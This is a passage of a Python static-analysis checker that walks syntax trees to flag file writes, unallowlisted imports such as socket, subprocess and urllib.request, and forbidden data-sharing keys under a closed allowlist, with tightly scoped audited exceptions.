) -> tuple[dict[str, set[str]], dict[str, list[set[str]]], dict[str, str]]:
    """Collect string constants, string sequences, and callable/module aliases in a scope.

    Walks Assign, AnnAssign, NamedExpr, and MatchAs!
    """
    str_env: dict[str, set[str]] = {k: set(v) for k, v in (parent_str_env or {}).items()}
    seq_env: dict[str, list[set[str]]] = dict(parent_seq_env or {})
    alias_env: dict[str, str] = dict(parent_alias_env or {})

    def _alias_of(expr: ast.AST) -> str | None:
        if isinstance(expr, ast.Name):
            return alias_env.get(expr.id, expr.id)
        if isinstance(expr, ast.Attribute):
            # e.g. Path("out.dat").write_text -> "<Path>.write_text"
            if (
                isinstance(expr.value, ast.Call)
                and isinstance(expr.value.func, (ast.Name, ast.Attribute))
            ):
                base = _alias_of(expr.value.func)
                if base in ("Path", "pathlib.Path", "PosixPath", "WindowsPath"):
                    return f"<PathInstance>.{expr.attr}"
            base = _alias_of(expr.value)
            if base:
                return f"{base}.{expr.attr}"
        return None

    def _record_binding(name: str, value: ast.AST | None) -> None:
        if value is None:
            return
        vals, _ = _resolve_str_values(value, str_env, seq_env=seq_env)
        if vals:
            str_env.setdefault(name, set()).update(vals)
        seq = _resolve_seq_of_strings(value, str_env, seq_env)
        if seq is not None:
            seq_env[name] = seq
        al = _alias_of(value)
        if al:
            alias_env[name] = al

    def _bind_target(tgt: ast.AST, val: ast.AST | None) -> None:
        if val is None:
            return
        if isinstance(tgt, ast.Name):
            _record_binding(tgt.id, val)
        elif isinstance(tgt, (ast.Tuple, ast.List)) and isinstance(val, (ast.Tuple, ast.List)):
            if len(tgt.elts) == len(val.elts):
                for te, ve in zip(tgt.elts, val.elts):
                    _bind_target(te, ve)

    def _iter_scope_nodes(nodes: list[ast.stmt]):
        """Yield AST nodes belonging to this scope in forward order without descending into nested defs."""
        for cur in nodes:
            yield cur
            if isinstance(cur, (ast.FunctionDef, ast.AsyncFunctionDef)):
                continue
            for child in ast.iter_child_nodes(cur):
                if isinstance(child, (ast.FunctionDef, ast.AsyncFunctionDef)):
                    continue
                if isinstance(child, ast.stmt):
                    yield from _iter_scope_nodes([child])
                else:
                    yield child
                    for sub in ast.walk(child):
                        if sub is not child and not isinstance(sub, (ast.FunctionDef, ast.AsyncFunctionDef)):
                            yield sub

    # Seed from imports, assignments, tuple unpacks, AugAssign(+=), and for-loops (2 passes).
    scope_nodes = list(_iter_scope_nodes(body))
    applied_aug_ids: set[int] = set()
    for _pass in range(2):
        for node in scope_nodes:
            if isinstance(node, ast.Import):
                for a in node.names:
                    local = a.asname or a.name.split(".")[0]
                    alias_env[local] = a.name
            elif isinstance(node, ast.ImportFrom):
                mod = node.module or ""
                for a in node.names:
                    if a.name == "*":
                        continue
                    local = a.asname or a.name
                    alias_env[local] = f"{mod}.{a.name}" if mod else a.name
            elif isinstance(node, ast.Assign):
                for tgt in node.targets:
                    _bind_target(tgt, node.value)
            elif isinstance(node, ast.AnnAssign) and isinstance(node.target, ast.Name):
                _record_binding(node.target.id, node.value)
            elif isinstance(node, ast.NamedExpr) and isinstance(node.target, ast.Name):
                _record_binding(node.target.id, node.value)
            elif (
                isinstance(node, ast.AugAssign)
                and isinstance(node.op, ast.Add)
                and isinstance(node.target, ast.Name)
                and id(node) not in applied_aug_ids
            ):
                base_vals = str_env.get(node.target.id)
                add_vals, _ = _resolve_str_values(node.value, str_env, seq_env=seq_env)
                if base_vals and add_vals:
                    applied_aug_ids.add(id(node))
                    combined = {a + b for a in list(base_vals)[:8] for b in list(add_vals)[:8]}
                    str_env[node.target.id] = set(base_vals) | combined
            elif isinstance(node, ast.For):
                if isinstance(node.target, ast.Name):
                    seq = _resolve_seq_of_strings(node.iter, str_env, seq_env)
                    if seq:
                        for item_set in seq:
                            str_env.setdefault(node.target.id, set()).update(item_set)
                elif isinstance(node.target, (ast.Tuple, ast.List)) and isinstance(node.iter, (ast.List, ast.Tuple)):
                    for elt in node.iter.elts:
                        if isinstance(elt, (ast.Tuple, ast.List)) and len(elt.elts) == len(node.target.elts):
                            for te, ve in zip(node.target.elts, elt.elts):
                                _bind_target(te, ve)
            elif isinstance(node, ast.Match):
                # Propagate match subject to ast.MatchAs patterns (`match x: case y:`)
                for case in node.cases:
                    for sub in ast.walk(case.pattern):
                        if isinstance(sub, ast.MatchAs) and sub.name:
                            _record_binding(sub.name, node.subject)

    return str_env, seq_env, alias_env


def _resolve_import_module(rel_posix: str, node: ast.ImportFrom) -> str:
    """Resolve relative or absolute ImportFrom module name to a dotted string."""
    if node.level == 0:
        return node.module or ""
    parts = pathlib.PurePosixPath(rel_posix).with_suffix("").parts
    if parts and parts[-1] == "__init__":
        parts = parts[:-1]
    base = parts[:-node.level] if node.level <= len(parts) else ()
    if node.module:
        return ".".join((*base, node.module))
    return ".".join(base)


def _is_truthy_ast_value(node: ast.AST | None) -> bool:
    """Fail-closed truthiness check for training/sharing flags (False/None/0 are safe)."""
    if node is None:
        return False
    if isinstance(node, ast.Constant):
        return bool(node.value)
    # Any non-constant expression for a training flag fails closed!
    return True


def _check_training_key_value(
    rel_posix: str,
    lineno: int,
    key_vals: set[str],
    val_node: ast.AST | None,
    findings: list[str],
    *,
    always_forbid_key: bool = False,
) -> None:
    for k in key_vals:
        kl = k.strip().lower()
        if kl in FORBIDDEN_TRAINING_HEADERS:
            findings.append(
                f"{rel_posix}:L{lineno}: forbidden training/data-sharing header {k!r}"
            )
        elif kl in FORBIDDEN_TRAINING_KEYS:
            if always_forbid_key or _is_truthy_ast_value(val_node):
                findings.append(
                    f"{rel_posix}:L{lineno}: forbidden training/data-sharing field/key {k!r}"
                )


def _is_read_only_mode(mode_node: ast.AST | None, str_env: dict[str, set[str]]) -> bool:
    """Return True ONLY when open/Path.open mode is provably read-only."""
    if mode_node is None:
        return True  # default mode of open() / Path.open() is 'r'
    vals, is_dyn = _resolve_str_values(mode_node, str_env)
    if is_dyn or not vals:
        return False  # fail closed on dynamic/unknown mode!
    return all(
        m in ("r", "rb", "rt", "rU", "U")
        and not any(c in m for c in ("w", "a", "x", "+"))
        for m in vals
    )


def _has_star_args_or_kwargs(call: ast.Call) -> bool:
    """Return True if a call unpacks *args or **kwargs (fail closed on security boundaries)."""
    return any(isinstance(a, ast.Starred) for a in call.args) or any(
        kw.arg is None for kw in call.keywords
    )


_ALLOWED_OS_OPEN_READONLY_FLAGS: frozenset[str] = frozenset({
    "O_RDONLY", "O_NONBLOCK", "O_CLOEXEC", "O_NOFOLLOW", "O_DIRECTORY",
})


def _is_strict_readonly_os_open_flags(flags_node: ast.AST | None) -> bool:
    """Return True ONLY when `os.open` flags AST is strictly bitwise-OR of read-only flags with O_RDONLY."""
    if flags_node is None:
        return False
    saw_rdonly = False

    def _ok(node: ast.AST) -> bool:
        nonlocal saw_rdonly
        if isinstance(node, ast.BinOp) and isinstance(node.op, ast.BitOr):
            return _ok(node.left) and _ok(node.right)
        if (
            isinstance(node, ast.Attribute)
            and isinstance(node.value, ast.Name)
            and node.value.id == "os"
            and node.attr in _ALLOWED_OS_OPEN_READONLY_FLAGS
        ):
            if node.attr == "O_RDONLY":
                saw_rdonly = True
            return True
        # Exact audited `getattr(os, "O_NONBLOCK", 0)` in packages/spine/store/anchor.py
        if (
            isinstance(node, ast.Call)
            and isinstance(node.func, ast.Name)
            and node.func.id == "getattr"
            and not node.keywords
            and len(node.args) == 3
            and isinstance(node.args[0], ast.Name)
            and node.args[0].id == "os"
            and isinstance(node.args[1], ast.Constant)
            and node.args[1].value == "O_NONBLOCK"
            and isinstance(node.args[2], ast.Constant)
            and node.args[2].value == 0
        ):
            return True
        return False

    return _ok(flags_node) and saw_rdonly


def _classify_file_write_call(
    call: ast.Call,
    str_env: dict[str, set[str]],
    alias_env: dict[str, str],
    expr_env: dict[str, ast.AST] | None = None,
    *,
    rel_posix: str = "",
    func_name: str = "<module>",
) -> tuple[bool, ast.AST | None, str]:
    """Detect direct, aliased, bound, and unbound file-write calls.

    Returns `(is_write, path_arg_node, kind_label)`.
    """
    fn = call.func
    # Resolve effective target name via alias_env
    resolved: str | None = None
    is_bound_method = False
    if isinstance(fn, ast.Name):
        resolved = alias_env.get(fn.id, fn.id)
    elif isinstance(fn, ast.Attribute):
        if isinstance(fn.value, ast.Name):
            base = alias_env.get(fn.value.id, fn.value.id)
            resolved = f"{base}.{fn.attr}"
            # If base is NOT a class/module (e.g., `path.open(...)`), it's a bound method
            if base not in ("pathlib.Path", "Path", "PosixPath", "WindowsPath", "os", "posix", "io", "codecs", "shutil", "tempfile", "json", "csv", "dataclasses", "packages.spine.proof.export"):
                is_bound_method = True
        elif (
            isinstance(fn.value, ast.Call)
            and isinstance(fn.value.func, (ast.Name, ast.Attribute))
        ):
            resolved = f"<instance>.{fn.attr}"
            is_bound_method = True
        elif isinstance(fn.value, ast.BinOp) and isinstance(fn.value.op, ast.Div):
            # e.g. `(outdir / "file.txt").write_text(...)`
            resolved = f"<PathExpr>.{fn.attr}"
            is_bound_method = True
        elif isinstance(fn.value, ast.Attribute):
            # e.g. `pathlib.Path.open(p, 'w')` or `packages.spine.proof.export.write_export(...)`
            parts: list[str] = [fn.attr]
            cur: ast.AST = fn.value
            while isinstance(cur, ast.Attribute):
                parts.append(cur.attr)
                cur = cur.value
            if isinstance(cur, ast.Name):
                parts.append(alias_env.get(cur.id, cur.id))
                resolved = ".".join(reversed(parts))
            else:
                resolved = f"<expr>.{fn.attr}"
                is_bound_method = True
        else:
            # P0-3: Any expression receiver (`[Path(...)][0].write_text(...)`, `(a if c else b).open('w')`,
            # `(p := Path(...)).write_bytes(...)`) is treated as a bound method!
            resolved = f"<expr>.{fn.attr}"
            is_bound_method = True

    if not resolved:
        return False, None, ""

    # 1. open(...) / io.open(...) / codecs.open(...) / io.FileIO(...) (direct or aliased `w = open`)
    if resolved in ("open", "builtins.open", "io.open", "codecs.open", "io.FileIO", "_io.FileIO", "FileIO"):
        path_arg = call.args[0] if (call.args and not isinstance(call.args[0], ast.Starred)) else next(
            (kw.value for kw in call.keywords if kw.arg == "file"), None
        )
        if _has_star_args_or_kwargs(call):
            return True, path_arg, f"{resolved}(*args/**kwargs)"
        mode_node = None
        if len(call.args) >= 2:
            mode_node = call.args[1]
        for kw in call.keywords:
            if kw.arg == "mode":
                mode_node = kw.value
        if not _is_read_only_mode(mode_node, str_env):
            return True, path_arg, resolved
        return False, None, ""

    # 2. Unbound Path.open(self_path, mode='w') vs bound path.open(mode='w')!
    if resolved in (
        "Path.open", "pathlib.Path.open", "PosixPath.open", "WindowsPath.open",
    ):
        path_arg = call.args[0] if (call.args and not isinstance(call.args[0], ast.Starred)) else None
        if _has_star_args_or_kwargs(call):
            return True, path_arg, f"unbound {resolved}(*args/**kwargs)"
        # Unbound: arg 0 is self (the Path!), arg 1 is mode!
        mode_node = call.args[1] if len(call.args) >= 2 else None
        for kw in call.keywords:
            if kw.arg == "mode":
                mode_node = kw.value
        if not _is_read_only_mode(mode_node, str_env):
            return True, path_arg, f"unbound {resolved}"
        return False, None, ""

    if (resolved.endswith(".open") and is_bound_method) or resolved == "<PathInstance>.open":
        # Scope `_OPENER.open(req)` carveout STRICTLY to `packages/spine/api/oidc.py::_fetch`!
        if (
            rel_posix == "packages/spine/api/oidc.py"
            and func_name == "_fetch"
            and isinstance(fn, ast.Attribute)
            and isinstance(fn.value, ast.Name)
            and fn.value.id == "_OPENER"
        ):
            return False, None, ""
        path_arg = fn.value if isinstance(fn, ast.Attribute) else None
        if _has_star_args_or_kwargs(call):
            return True, path_arg, f"{resolved}(*args/**kwargs)"
        mode_node = call.args[0] if len(call.args) >= 1 else None
        for kw in call.keywords:
            if kw.arg == "mode":
                mode_node = kw.value
        if not _is_read_only_mode(mode_node, str_env):
            return True, path_arg, resolved
        return False, None, ""

    # 3. Path.write_text / Path.write_bytes / Path.{rename,replace,copy,move,hardlink_to,symlink_to,touch}
    if (
        resolved.endswith(".write_text")
        or resolved.endswith(".write_bytes")
        or resolved in ("write_text", "write_bytes")
    ):
        path_arg = (
            fn.value if (isinstance(fn, ast.Attribute) and is_bound_method)
            else (call.args[0] if call.args else None)
        )
        return True, path_arg, resolved
    if (
        resolved.endswith((".rename", ".hardlink_to", ".symlink_to", ".touch", ".move"))
        or (resolved.endswith(".copy") and is_bound_method and (call.args or call.keywords))
        or resolved in (
            "Path.replace", "pathlib.Path.replace", "PosixPath.replace", "WindowsPath.replace",
            "Path.rename", "pathlib.Path.rename", "Path.copy", "pathlib.Path.copy",
            "Path.move", "pathlib.Path.move", "Path.hardlink_to", "Path.symlink_to", "Path.touch",
        )
        or (
            resolved.endswith(".replace")
            and is_bound_method
            and (len(call.args) == 1 or _has_star_args_or_kwargs(call))
        )
    ):
        path_arg = (
            fn.value if (isinstance(fn, ast.Attribute) and is_bound_method)
            else (call.args[0] if call.args else None)
        )
        return True, path_arg, resolved

    # 4. write_export (direct, aliased, or qualified `packages.spine.proof.export.write_export`)
    if resolved == "write_export" or resolved.endswith(".write_export"):
        path_arg = call.args[0] if call.args else None
        return True, path_arg, "write_export"

    # 5. os.write / pwrite / writev / pwritev / sendfile / copy_file_range / truncate / fdopen / open
    if resolved in (
        "os.write", "posix.write",
        "os.pwrite", "posix.pwrite",
        "os.writev", "posix.writev",
        "os.pwritev", "posix.pwritev",
        "os.sendfile", "posix.sendfile",
        "os.copy_file_range", "posix.copy_file_range",
        "os.truncate", "posix.truncate",
        "os.ftruncate", "posix.ftruncate",
    ):
        return True, None, resolved
    if resolved in ("os.fdopen", "posix.fdopen"):
        if _has_star_args_or_kwargs(call):
            return True, None, f"{resolved}(*args/**kwargs)"
        mode_node = call.args[1] if len(call.args) >= 2 else None
        for kw in call.keywords:
            if kw.arg == "mode":
                mode_node = kw.value
        if not _is_read_only_mode(mode_node, str_env):
            return True, None, resolved
        return False, None, ""
    if resolved in ("os.open", "posix.open"):
        path_arg = call.args[0] if (call.args and not isinstance(call.args[0], ast.Starred)) else None
        if _has_star_args_or_kwargs(call):
            return True, path_arg, f"{resolved}(*args/**kwargs)"
        flags_node = call.args[1] if len(call.args) >= 2 else next(
            (kw.value for kw in call.keywords if kw.arg == "flags"), None
        )
        if isinstance(flags_node, ast.Name) and expr_env and flags_node.id in expr_env:
            flags_node = expr_env[flags_node.id]
        if not _is_strict_readonly_os_open_flags(flags_node):
            return True, path_arg, resolved
        return False, None, ""

    # 6. tempfile.NamedTemporaryFile (fail closed on *args/**kwargs, dir=, or non-True delete=) / mkstemp
    if resolved in ("tempfile.NamedTemporaryFile", "NamedTemporaryFile"):
        if _has_star_args_or_kwargs(call):
            return True, None, "NamedTemporaryFile(*args/**kwargs)"
        has_dir = any(kw.arg == "dir" for kw in call.keywords) or len(call.args) >= 6
        delete_kw = next((kw.value for kw in call.keywords if kw.arg == "delete"), None)
        delete_ok = delete_kw is None or (
            isinstance(delete_kw, ast.Constant) and delete_kw.value is True
        )
        if has_dir or not delete_ok:
            return True, None, "NamedTemporaryFile(non-ephemeral)"
        return False, None, ""
    if resolved in ("tempfile.mkstemp", "mkstemp", "tempfile.mkdtemp", "mkdtemp"):
        return True, None, resolved
    if resolved in (
        "tempfile.TemporaryFile", "TemporaryFile",
        "tempfile.SpooledTemporaryFile", "SpooledTemporaryFile",
    ):
        if _has_star_args_or_kwargs(call) or any(kw.arg == "dir" for kw in call.keywords):
            return True, None, f"{resolved}(non-ephemeral)"
        return False, None, ""

    # 7. Additional persistence sinks: sqlite3.connect / sqlite3.Connection,
    #    logging.*FileHandler, shutil.copy*/move/make_archive/unpack_archive, os.rename/replace/link/symlink/mknod
    if resolved in ("sqlite3.connect", "sqlite3.Connection"):
        db_arg = call.args[0] if (call.args and not isinstance(call.args[0], ast.Starred)) else next(
            (kw.value for kw in call.keywords if kw.arg == "database"), None
        )
        if _has_star_args_or_kwargs(call) or rel_posix not in ALLOWED_SQLITE3_IMPORTERS:
            return True, db_arg, resolved
        db_vals, db_dyn = _resolve_str_values(db_arg, str_env) if db_arg is not None else (set(), True)
        if db_dyn or db_vals != {":memory:"}:
            return True, db_arg, resolved
        return False, None, ""
    if resolved in (
        "logging.FileHandler", "FileHandler",
        "logging.handlers.FileHandler", "logging.handlers.RotatingFileHandler",
        "logging.handlers.TimedRotatingFileHandler", "logging.handlers.WatchedFileHandler",
        "shutil.copy", "shutil.copy2", "shutil.copyfile", "shutil.copytree",
        "shutil.move", "shutil.make_archive", "shutil.copyfileobj",
        "shutil._make_tarball", "shutil._make_zipfile", "shutil.unpack_archive",
        "os.rename", "os.replace", "os.link", "os.symlink", "os.mknod",
        "posix.rename", "posix.replace", "posix.link", "posix.symlink",
    ):
        return True, (call.args[0] if call.args else None), resolved

    return False, None, ""


def _all_bound_names_in_node(node: ast.AST) -> set[str]:
    """Return EVERY variable name bound inside `node`, including ast.MatchAs / MatchStar / MatchMapping."""
    names: set[str] = set()
    for sub in ast.walk(node):
        if isinstance(sub, ast.Name) and isinstance(sub.ctx, ast.Store):
            names.add(sub.id)
        elif isinstance(sub, ast.MatchAs) and sub.name:
            names.add(sub.name)
        elif isinstance(sub, ast.MatchStar) and sub.name:
            names.add(sub.name)
        elif isinstance(sub, ast.MatchMapping) and sub.rest:
            names.add(sub.rest)
        elif isinstance(sub, ast.ExceptHandler) and sub.name:
            names.add(sub.name)
    return names


def _all_binding_counts(node: ast.AST) -> dict[str, int]:
    """Single-pass count of EVERY binding/shadowing site for all names in `node`."""
    counts: dict[str, int] = {}
    for n in ast.walk(node):
        nm: str | None = None
        if isinstance(n, ast.Name) and isinstance(n.ctx, ast.Store):
            nm = n.id
        elif isinstance(n, ast.arg):
            nm = n.arg
        elif isinstance(n, (ast.MatchAs, ast.MatchStar)) and n.name:
            nm = n.name
        elif isinstance(n, ast.MatchMapping) and n.rest:
            nm = n.rest
        elif isinstance(n, ast.ExceptHandler) and n.name:
            nm = n.name
        elif isinstance(n, (ast.FunctionDef, ast.AsyncFunctionDef, ast.ClassDef)):
            nm = n.name
        elif isinstance(n, ast.alias):
            nm = n.asname or n.name.split(".")[0]
        if nm is not None:
            counts[nm] = counts.get(nm, 0) + 1
    return counts


def _count_name_bindings(node: ast.AST, name: str) -> int:
    """Count EVERY binding/shadowing site for `name` (Store, arg, Match*, ExceptHandler, def/class/alias)."""
    return _all_binding_counts(node).get(name, 0)


def _is_audited_ephemeral_tempdir_write(
    rel_posix: str,
    func_node: ast.FunctionDef | ast.AsyncFunctionDef | None,
    write_call: ast.Call,
    path_arg: ast.AST | None,
) -> bool:
    """Strictly verify a file write lives inside a zero-arg `with tempfile.TemporaryDirectory() as d:`.

    Closes BOTH Round-3 bypasses on `_is_audited_worker_ca_pin_write`:
      1. `tempfile.TemporaryDirectory(dir=..., delete=False)` — REFUSED because
         `TemporaryDirectory()` MUST take ZERO positional and ZERO keyword args!
      2. `match target_path: case pinned:` — REFUSED because ANY rebinding of
         the path variable or tempdir variable (including `ast.MatchAs`,
         `ast.MatchStar`, `ast.MatchMapping`, `ast.Assign`, `ast.AnnAssign`,
         `ast.NamedExpr`, `ast.For`, `ast.With`) disqualifies the carveout!
    """
    if func_node is None:
        return False
    allowed_funcs = ALLOWED_EPHEMERAL_TEMPDIR_WRITE_FUNCS.get(rel_posix, frozenset())
    if func_node.name not in allowed_funcs:
        return False
    if not isinstance(path_arg, ast.Name):
        return False
    target_var = path_arg.id

    # Require `tempfile` and `os` to never be shadowed inside `func_node` (P0-3 B3.7 & R2-prepush)!
    if _count_name_bindings(func_node, "tempfile") != 0 or _count_name_bindings(func_node, "os") != 0:
        return False

    # Walk parent `ast.With` blocks inside func_node that contain `write_call`.
    for node in ast.walk(func_node):
        if not isinstance(node, ast.With):
            continue
        if not any(sub is write_call for sub in ast.walk(node)):
            continue
        for item in node.items:
            ctx = item.context_expr
            if not (
                isinstance(ctx, ast.Call)
                and isinstance(ctx.func, ast.Attribute)
                and isinstance(ctx.func.value, ast.Name)
                and ctx.func.value.id == "tempfile"
                and ctx.func.attr == "TemporaryDirectory"
            ):
                continue
            # STRICT: zero positional args AND zero keyword args (blocks dir=... and delete=False!).
            if ctx.args or ctx.keywords:
                continue
            if not isinstance(item.optional_vars, ast.Name):
                continue
            dir_var = item.optional_vars.id

            # Verify `dir_var` is NEVER rebound inside the `with` body (including MatchAs!).
            body_mod = ast.Module(body=node.body, type_ignores=[])
            if dir_var in _all_bound_names_in_node(body_mod):
                continue

            def _is_safe_temp_join(var_name: str, *, require_before_lineno: int | None = None) -> bool:
                # Exhaustive binding check (catches AugAssign, MatchAs, For, With, ExceptHandler, etc. — P0-3 B3.6!)
                if _count_name_bindings(body_mod, var_name) != 1:
                    return False
                bindings: list[tuple[int, ast.AST, bool]] = []
                top_body_ids = {id(st) for st in node.body}
                for sub in ast.walk(body_mod):
                    if isinstance(sub, ast.Assign):
                        for t in sub.targets:
                            if isinstance(t, ast.Name) and t.id == var_name:
                                bindings.append((sub.lineno, sub.value, id(sub) in top_body_ids))
                            elif isinstance(t, (ast.Tuple, ast.List)):
                                if var_name in _all_bound_names_in_node(t):
                                    return False
                    elif isinstance(sub, ast.AugAssign) and isinstance(sub.target, ast.Name) and sub.target.id == var_name:
                        return False
                    elif isinstance(sub, ast.AnnAssign) and isinstance(sub.target, ast.Name) and sub.target.id == var_name:
                        return False
                    elif isinstance(sub, ast.NamedExpr) and isinstance(sub.target, ast.Name) and sub.target.id == var_name:
                        return False
                    elif isinstance(sub, ast.MatchAs) and sub.name == var_name:
                        return False
                    elif isinstance(sub, ast.MatchStar) and sub.name == var_name:
                        return False
                    elif isinstance(sub, ast.MatchMapping) and sub.rest == var_name:
                        return False
                    elif isinstance(sub, ast.ExceptHandler) and sub.name == var_name:
                        return False
                    elif isinstance(sub, ast.For) and var_name in _all_bound_names_in_node(sub.target):
                        return False
                    elif isinstance(sub, ast.With) and any(
                        wi.optional_vars is not None and var_name in _all_bound_names_in_node(wi.optional_vars)
                        for wi in sub.items
                    ):
                        return False
                if len(bindings) != 1:
                    return False
                bind_lineno, rhs, is_top_level = bindings[0]
                if not is_top_level:
                    return False
                if require_before_lineno is not None and bind_lineno >= require_before_lineno:
                    return False
                return bool(
                    isinstance(rhs, ast.Call)
                    and isinstance(rhs.func, ast.Attribute)
                    and rhs.func.attr == "join"
                    and isinstance(rhs.func.value, ast.Attribute)
                    and rhs.func.value.attr == "path"
                    and isinstance(rhs.func.value.value, ast.Name)
                    and rhs.func.value.value.id == "os"
                    and len(rhs.args) == 2
                    and not rhs.keywords
                    and isinstance(rhs.args[0], ast.Name)
                    and rhs.args[0].id == dir_var
                    and isinstance(rhs.args[1], ast.Constant)
                    and isinstance(rhs.args[1].value, str)
                    and "/" not in rhs.args[1].value
                    and "\\" not in rhs.args[1].value
                    and rhs.args[1].value not in ("", ".", "..")
                )

            if _is_safe_temp_join(target_var, require_before_lineno=write_call.lineno):
                return True

            # Also verify `for path, raw in ((qpath, ...), (rpath, ...), ...):` where
            # every iterated path variable satisfies `_is_safe_temp_join` and `target_var`
            # is NEVER rebound outside that single `for` target!
            if rel_posix == "packages/spine/store/anchor.py":
                for sub in ast.walk(body_mod):
                    if (
                        isinstance(sub, ast.For)
                        and any(x is write_call for x in ast.walk(sub))
                        and isinstance(sub.target, ast.Tuple)
                        and len(sub.target.elts) == 2
                        and isinstance(sub.target.elts[0], ast.Name)
                        and sub.target.elts[0].id == target_var
                        and isinstance(sub.iter, (ast.Tuple, ast.List))
                        and sub.iter.elts
                        and all(
                            isinstance(pair, ast.Tuple)
                            and len(pair.elts) == 2
                            and isinstance(pair.elts[0], ast.Name)
                            and _is_safe_temp_join(pair.elts[0].id)
                            for pair in sub.iter.elts
                        )
                    ):
                        # Ensure target_var is not rebound inside the loop body (incl. MatchAs!)
                        loop_body = ast.Module(body=sub.body, type_ignores=[])
                        if target_var not in _all_bound_names_in_node(loop_body):
                            return True
    return False


_STR_RESOLVABLE_CALL_NAMES: frozenset[str] = frozenset({
    "chr", "bytes", "bytearray",
})
_STR_RESOLVABLE_CALL_ATTRS: frozenset[str] = frozenset({
    "fromhex", "b64decode", "urlsafe_b64decode", "b32decode", "b16decode",
    "decode", "encode", "lower", "upper", "strip", "lstrip", "rstrip",
    "replace", "join", "format",
})


def _is_str_resolvable_call(node: ast.Call) -> bool:
    fn = node.func
    if isinstance(fn, ast.Name):
        return fn.id in _STR_RESOLVABLE_CALL_NAMES
    if isinstance(fn, ast.Attribute):
        return fn.attr in _STR_RESOLVABLE_CALL_ATTRS
    return False


def scan_python_source(
    source_text: str,
    rel_posix: str,
    *,
    tree_kind: str = "packages",
    forbid_test_imports: bool = True,
) -> list[str]:
    """Scan a single shipped Python module under closed positive allowlists."""
    findings: list[str] = []
    try:
        tree = ast.parse(source_text, filename=rel_posix)
    except SyntaxError as exc:
        return [f"{rel_posix}: syntax error ({exc})"]

    doc_ids: set[int] = set()
    direct_call_func_ids: set[int] = set()
    allowed_providers_load_ids: set[int] = set()
    allowed_sys_os_sub_load_ids: set[int] = set()
    allowed_top = (
        ALLOWED_PACKAGES_TOP_IMPORTS
        if tree_kind == "packages"
        else ALLOWED_EVALS_TOP_IMPORTS
    )

    # Track all imported module aliases (so `s = sys; getattr(s, ...)` is caught!)
    module_alias_names: set[str] = set()

    def _is_providers_ref(n: ast.AST) -> bool:
        return (
            (isinstance(n, ast.Name) and n.id == "PROVIDERS")
            or (isinstance(n, ast.Attribute) and n.attr == "PROVIDERS")
        )

    # ── Single-pass module scan: doc_ids + direct_call_func_ids + read-only PROVIDERS + Pass A Imports ──
    for node in ast.walk(tree):
        if isinstance(node, (ast.Module, ast.ClassDef, ast.FunctionDef, ast.AsyncFunctionDef)):
            if node.body and _is_docstring_expr(node.body[0], 0):
                doc_ids.add(id(node.body[0]))
                doc_ids.add(id(node.body[0].value))
        elif isinstance(node, ast.Attribute):
            if (
                isinstance(node.value, ast.Name)
                and node.value.id in ("subprocess", "os", "posix", "sys", "logging", "inspect", "sqlite3")
            ):
                allowed_sys_os_sub_load_ids.add(id(node.value))
        elif isinstance(node, ast.Subscript) and isinstance(node.ctx, ast.Load) and _is_providers_ref(node.value):
            allowed_providers_load_ids.add(id(node.value))
        elif isinstance(node, ast.Compare):
            for op, comp in zip(node.ops, node.comparators):
                if isinstance(op, (ast.In, ast.NotIn)) and _is_providers_ref(comp):
                    allowed_providers_load_ids.add(id(comp))
        elif isinstance(node, ast.Call):
            direct_call_func_ids.add(id(node.func))
            if (
                isinstance(node.func, ast.Name)
                and node.func.id == "getattr"
                and rel_posix == "packages/spine/store/anchor.py"
                and len(node.args) >= 2
                and isinstance(node.args[0], ast.Name)
                and node.args[0].id == "os"
                and isinstance(node.args[1], ast.Constant)
                and node.args[1].value == "O_NONBLOCK"
            ):
                allowed_sys_os_sub_load_ids.add(id(node.args[0]))
            if (
                isinstance(node.func, ast.Name)
                and node.func.id == "sorted"
                and len(node.args) == 1
                and _is_providers_ref(node.args[0])
            ):
                allowed_providers_load_ids.add(id(node.args[0]))
        elif isinstance(node, ast.Import):
            for alias in node.names:
                mod = alias.name
                top = mod.split(".")[0]
                local = alias.asname or top
                module_alias_names.add(local)
                if top not in allowed_top and not (
                    rel_posix == "packages/spine/api/json_strict.py"
                    and mod == "email.message"
                    and alias.asname is None
                ):
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: unallowlisted import {mod!r}"
                    )
                if forbid_test_imports and "tests" in mod.split("."):
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: forbidden test import {mod!r}"
                    )
                if top == "socket" and rel_posix not in ALLOWED_SOCKET_IMPORTERS:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: unallowlisted socket import"
                    )
                if top == "http":
                    if rel_posix not in ALLOWED_HTTP_CLIENT_IMPORTERS:
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: unallowlisted http import {mod!r} (only `from http import HTTPStatus` permitted)"
                        )
                    elif mod != "http.client" or alias.asname is not None:
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: unallowlisted http submodule/alias import {mod!r}"
                        )
                if top == "logging":
                    if mod != "logging" or alias.asname is not None:
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: forbidden logging submodule/alias import {mod!r}"
                        )
                if top == "inspect":
                    if rel_posix not in ALLOWED_INSPECT_IMPORTERS or mod != "inspect" or alias.asname is not None:
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: unallowlisted inspect import {mod!r}"
                        )
                if top == "starlette":
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: forbidden whole-module starlette import {mod!r}"
                    )
                if top == "fastapi":
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: forbidden whole-module fastapi import {mod!r}"
                    )
                if top == "sqlite3":
                    if rel_posix not in ALLOWED_SQLITE3_IMPORTERS or mod != "sqlite3" or alias.asname is not None:
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: unallowlisted sqlite3 import {mod!r}"
                        )
                if (mod == "urllib.request" or mod.startswith("urllib.request.")):
                    if rel_posix not in ALLOWED_URLLIB_REQUEST_IMPORTERS or rel_posix == "packages/spine/api/app.py":
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: unallowlisted urllib.request import"
                        )
                if top in ("os", "posix", "sys") and alias.asname is not None:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: aliased import of {mod!r} forbidden"
                    )
                if top == "subprocess":
                    if rel_posix not in ALLOWED_SUBPROCESS_IMPORTERS:
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: unallowlisted subprocess import"
                        )
                    elif alias.asname is not None or mod != "subprocess":
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: aliased/submodule subprocess import forbidden"
                        )
                if top == "importlib" and rel_posix not in ALLOWED_IMPORTLIB_IMPORTERS:
                    findings.append(
